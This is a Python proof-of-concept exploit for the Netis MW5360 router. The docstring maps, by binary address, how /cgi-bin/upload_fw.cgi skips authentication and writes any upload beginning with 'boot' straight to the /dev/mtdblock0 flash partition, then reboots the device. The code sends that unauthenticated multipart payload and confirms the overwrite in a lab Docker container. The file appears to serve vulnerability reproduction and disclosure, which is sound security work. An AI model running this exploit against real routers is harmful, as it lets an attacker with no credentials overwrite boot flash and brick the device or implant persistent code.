#!/usr/bin/env python3
"""VULN-mw5360-16 - Netis Systems MW5360 V1.0.1.7563 unauthenticated arbitrary
write into the flash partition via /cgi-bin/upload_fw.cgi ('boot' image type)
(CWE-306 missing authentication for critical function / CWE-494 download
without integrity check).

Chain (vendor binaries):

  boa (/bin/boa, MIPS, patched by the vendor) terminates a multipart/form-data
  POST to /cgi-bin/upload_fw.cgi, puts the uploaded bytes into a shared
  memory segment, writes {offset,size} to /tmp/realsize and executes
  /bin/netis.cgi with QUERY_STRING "shmid=<id>&size=<n>" (strings at
  0x40fd68 "shmid=%d&size=%lu", 0x40fd7c "/tmp/realsize", 0x40e054
  "upload_config", 0x40e064 "upload_fw").

  netis.cgi: IGD_GetCgiHandler (0x407900) walks IGD_CGI_FUN_MAP (0x43a8c0)
  and returns the handler *before* the session check whenever (flags & 2)
  is set.  upload_fw.cgi is entry 4: { "upload_fw.cgi", 0x41a940, 3 } -
  flags == 3 -> no session is ever required.  (upload_config.cgi is the very
  same handler with flags == 1 and is also reachable in the default MIB.)

  upload_fw (0x41a940) reads forms "shmid", "size", shmat()s the segment,
  applies the /tmp/realsize offset/size (0x41ac50), then decides the image
  type purely from a 4/6-byte ASCII magic at the start of the uploaded data:

    0x41aca8  memcmp(ptr, "cr6c",  4)       (config)

    0x41acc0  memcmp(ptr, "COMPCS",6)       (compressed config)
    0x41acf8  memcmp(ptr, "COMPDS",6)
    0x41ad1c  memcmp(ptr, "boot",  4)       (boot image)

  There is no signature, no CRC and no session check.  When the magic is
  "boot" the 0x34 flag is set (0x41b06c) and the success path ends in

    0x41b278  write_flash(ptr, size)        (helper 0x41a240)
                0x41a264  open("/dev/mtdblock0", O_RDWR)
                0x41a2a0  buf += 16, len -= 16   (skip the 16-byte header)
                0x41a2bc  write(fd, buf, len)    -> offset 0 of the partition
                0x41a310  sync() + ioctl(fd,0x20001261,0) + close()
    0x41b364  printf("[\"SUCCESS\"]")       (HTTP body)

  i.e. an unauthenticated remote client controls the first bytes of the
  flash partition /dev/mtdblock0 (in this lab image a 4 MiB file that
  emulates the boot partition).  After the write the handler also forks and
  runs system("sleep 3 && reboot &") (0x41b354, string 0x4288d8).

What this PoC proves (all checks must hold for PASS):
  1. no session is used at any point: skk_get routerState reports
     "login_flag":"0";
  2. baseline: /dev/mtdblock0 inside the container does not contain the
     per-run marker, md5 <M0>;
  3. control: a multipart upload of a file that does *not* start with the
     "boot" magic to the same URL returns no SUCCESS and leaves the md5
     unchanged (the magic gate is really evaluated);
  4. trigger: a multipart upload whose first 4 bytes are "boot"
     (16-byte header + marker) returns ["SUCCESS"], the md5 of
     /dev/mtdblock0 changes and the partition now starts with the marker
     (offset 0, the 16-byte header stripped).

The container observation (md5sum / head of /dev/mtdblock0) uses `docker
exec`; the image publishes only 80/tcp.  That is a lab helper and is
documented in the report.

Usage:
    python3 poc/vuln-mw5360-16-unauth-fw-flash-write.py --target http://127.0.0.1:56206
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-16-unauth-fw-flash-write.py --target 127.0.0.1 --port 56206
"""
import argparse
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
UPLOAD_PATH = "/cgi-bin/upload_fw.cgi"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    """Run a shell command inside the container (lab observation helper)."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=20)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def mtd_md5(container):
    rc, out = dexe(container, "md5sum /dev/mtdblock0 2>/dev/null")
    m = re.search(r"([0-9a-f]{32})", out)
    return m.group(1) if m else ""


def mtd_head(container, nbytes=256):
    rc, out = dexe(container, f"head -c {nbytes} /dev/mtdblock0 | busybox base64 2>/dev/null")
    b64 = "".join(out.split())
    try:
        import base64
        return base64.b64decode(b64, validate=False).decode("latin-1")
    except Exception:
        return ""


def multipart_upload(base, file_payload, filename="firmware.bin", field="update"):
    """POST a multipart/form-data body (the same shape the web UI sends).

    No Cookie header is added; the X-Repro-Nonce header goes in via
    http_request().
    """
    n = nonce().replace("-", "")[:16] or "repro"
    boundary = f"----NetisReproBoundary{n}"
    head = (f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{field}"; filename="{filename}"\r\n'
            f"Content-Type: application/octet-stream\r\n\r\n").encode()
    tail = f"\r\n--{boundary}--\r\n".encode()
    body = head + file_payload + tail
    return http_request(
        f"{base}{UPLOAD_PATH}",
        method="POST",
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}",
                 "Content-Length": str(len(body))},
        data=body,
    )


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    n = nonce()
    print(f"target={base} nonce={n or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    tag = (n or "nononce").replace("-", "_")
    marker = f"FLASHWRITE_{tag}"
    checks = Checks()

    # --- 1. no session used ------------------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = "?"
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    if m:
        lf = m.group(1)
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 2. baseline -------------------------------------------------------
    md5_before = mtd_md5(container)
    head_before = mtd_head(container)
    checks.add("baseline: /dev/mtdblock0 md5 read and marker absent",
               bool(md5_before) and marker not in head_before,
               f"md5={md5_before} head[:48]={head_before[:48]!r}")

    # --- 3. control: not a boot image --------------------------------------
    junk = b"JUNK-NOT-BOOT-" + tag.encode() + b"-0123456789"
    st, body = multipart_upload(base, junk, filename="junk.bin")
    md5_ctl = mtd_md5(container)
    checks.add("control: upload without 'boot' magic -> no SUCCESS, flash unchanged",
               st == 200 and "SUCCESS" not in body and md5_ctl == md5_before,
               f"HTTP {st} body={body.strip()[:60]!r} md5={md5_ctl}")

    # --- 4. trigger: 'boot' image type -------------------------------------
    payload = b"boot" + b"X" * 12 + marker.encode() + b"_0123456789"
    st, body = multipart_upload(base, payload, filename="fw.bin")
    md5_after = mtd_md5(container)
    head_after = mtd_head(container)
    ok = (st == 200 and "SUCCESS" in body and md5_after != md5_before
          and marker in head_after)
    checks.add("trigger: unauth multipart upload starting with 'boot' wrote the flash partition",
               ok, f"HTTP {st} body={body.strip()[:60]!r} md5 {md5_before} -> {md5_after} "
                   f"head[:64]={head_after[:64]!r}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container,
                          "md5_before": md5_before, "md5_after": md5_after},
                         ensure_ascii=False, indent=2))

    ev = (f"unauth multipart POST {UPLOAD_PATH} with a file starting 'boot' -> body {body.strip()[:20]!r}, "
          f"/dev/mtdblock0 md5 {md5_before}->{md5_after}, partition head {head_after[:48]!r}; "
          f"control (no boot magic) left md5 {md5_ctl}; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
